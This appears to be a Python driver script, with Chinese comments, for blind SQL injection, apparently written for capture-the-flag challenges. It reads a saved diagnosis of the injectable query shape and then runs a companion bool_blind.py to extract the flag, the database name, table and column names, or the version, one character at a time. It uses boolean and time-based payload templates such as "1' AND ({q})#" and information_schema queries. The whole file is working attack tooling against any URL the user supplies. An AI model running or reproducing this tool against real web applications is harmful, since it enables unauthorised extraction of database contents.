#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
run_extract.py —— 读 last_result.json（diag.py 的诊断结论），按那个结构抽数据

这样向导脚本就不用把 payload 结构写死了：
    1_diag.bat  -> 诊断，把可用结构写进 last_result.json
    2_extract.bat -> 调本脚本，自动用上那个结构

用法（一般由 bat 调用）：
    python run_extract.py                       # 用 last_result.json 里的 url/结构抽 flag
    python run_extract.py --what database       # 抽库名（验证用）
    python run_extract.py --what tables         # 列出所有表
    python run_extract.py --columns 表名        # 列出某表的列
    python run_extract.py --expr "..."          # 完全自定义
"""
import argparse
import json
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
META = os.path.join(HERE, "last_result.json")
BOOL_BLIND = os.path.join(HERE, "bool_blind.py")

DEFAULT = {
    "url": "",
    "base": "1",
    "shape": "(默认：单引号 + # + AND)",
    "true_payload": "1' AND ({q})#",
    "false_payload": "1' AND NOT ({q})#",
    "probe_true": "1' AND (1=1)#",
    "probe_false": "1' AND NOT (1=1)#",
}

EXPRS = {
    "flag": ("ascii(substr((select group_concat(flag) from flag),{i},1))>{c}",
             "从 flag 表读 flag"),
    "database": ("ascii(substr(database(),{i},1))>{c}", "读当前数据库名"),
    "tables": ("ascii(substr((select group_concat(table_name) from "
               "information_schema.tables where table_schema=database()),{i},1))>{c}",
               "列出当前库所有表名"),
    "version": ("ascii(substr(version(),{i},1))>{c}", "读数据库版本"),
}


def log(msg=""):
    sys.stdout.write(str(msg) + "\n")
    sys.stdout.flush()


def main(argv=None):
    p = argparse.ArgumentParser(description="按 diag.py 的诊断结论抽数据")
    p.add_argument("--what", default="flag", choices=sorted(EXPRS),
                   help="抽什么：flag / database / tables / version")
    p.add_argument("--columns", default=None, help="列出指定表的列名")
    p.add_argument("--expr", default=None, help="完全自定义表达式（含 {i} 和 {c}）")
    p.add_argument("--table", default=None)
    p.add_argument("--column", default=None)
    p.add_argument("--url", default=None, help="覆盖 last_result.json 里的 URL")
    p.add_argument("--threads", type=int, default=2)
    p.add_argument("--delay", type=float, default=0.1)
    p.add_argument("--max-chars", type=int, default=128)
    p.add_argument("--probe", action="store_true", help="只自检，不抽数据")
    p.add_argument("--proxy", default=None)
    p.add_argument("--time-blind", action="store_true",
                   help="强制用时间盲注判定（页面完全一样、只有快慢时）")
    p.add_argument("--time-threshold", type=float, default=None,
                   help="时间盲注阈值秒（默认 1.0）；调小更快但可能被抖动骗")
    a = p.parse_args(argv)

    meta = dict(DEFAULT)
    if os.path.exists(META):
        try:
            with open(META, encoding="utf-8") as f:
                meta.update(json.load(f))
            log("[i] 已读取诊断结论 last_result.json：结构 = %s" % meta.get("shape"))
        except Exception as e:  # noqa: BLE001
            log("[!] last_result.json 读取失败，用默认结构：%s" % e)
    else:
        log("[i] 没找到 last_result.json，用默认结构。")
        log("    建议先跑 1_diag.bat 诊断一次，那样结构才是按你的题算出来的。")

    # ---- 防过期：诊断结论里的延时探针必须是当前版本的形状 ----
    # 注意：true_payload / false_payload 是【带 {q} 的模板】，
    #      不能把成品探针塞进去（那会让脚本拼出语法垃圾、永远不睡）。
    if meta.get("kind") == "时间" and "IF(" not in (meta.get("true_payload") or ""):
        log("[!] 结论里的时间盲注 payload 是旧格式（没有 IF(...)），已自动修正。")
        log("    建议重新跑一次 1_diag.bat，让结论和当前脚本对齐。")
        try:
            import bool_blind as bb
            preset = "gt-id" if "'" in (meta.get("true_payload") or "") else "int"
            t_tpl, f_tpl = bb.PRESETS[preset]
            meta["true_payload"], meta["false_payload"] = t_tpl, f_tpl
            holder = type("A", (), {"true_payload": t_tpl, "false_payload": f_tpl,
                                    "time_probe": "SLEEP({s})", "sleep_seconds": None,
                                    "time_threshold": a.time_threshold or 1.0})()
            meta["probe_true"], meta["probe_false"] = bb.make_time_probes(holder)
            log("[i] 模板已改成：%s" % t_tpl)
            log("[i] 探针已改成：%s" % meta["probe_true"])
        except Exception as e:  # noqa: BLE001
            log("[!] 自动修正失败：%s" % e)

    url = a.url or meta.get("url") or ""
    if not url:
        log("[x] 没有目标 URL。请先跑 1_diag.bat，或用 --url 指定。")
        return 1
    if url.count("*") != 1:
        log("[!] URL 里必须正好有一个 *（payload 会整体替换它）：%s" % url)
        return 1

    if a.expr:
        expr, desc = a.expr, "自定义表达式"
    elif a.columns:
        expr = ("ascii(substr((select group_concat(column_name) from "
                "information_schema.columns where table_name='%s'),{i},1))>{c}"
                % a.columns.replace("'", "''"))
        desc = "列出 %s 的列名" % a.columns
    else:
        expr, desc = EXPRS[a.what]

    cmd = [sys.executable, BOOL_BLIND, "--url", url,
           "--true-payload", meta["true_payload"],
           "--false-payload", meta["false_payload"],
           "--probe-true", meta["probe_true"],
           "--probe-false", meta["probe_false"],
           "--expr", expr, "--max-chars", str(a.max_chars)]
    if a.table and a.column:
        cmd += ["--table", a.table, "--column", a.column]
    if a.proxy:
        cmd += ["--proxy", a.proxy]
    if a.time_blind:
        cmd += ["--time-blind"]
    if a.time_threshold is not None:          # 注意别用 if a.time_threshold:（0 会被当成假）
        cmd += ["--time-threshold", str(a.time_threshold)]
    if a.probe:
        cmd += ["--probe"]
    else:
        cmd += ["--threads", str(a.threads), "--delay", str(a.delay)]

    log("任务: %s" % desc)
    log("-" * 66)
    r = subprocess.run(cmd)
    return r.returncode


if __name__ == "__main__":
    sys.exit(main())
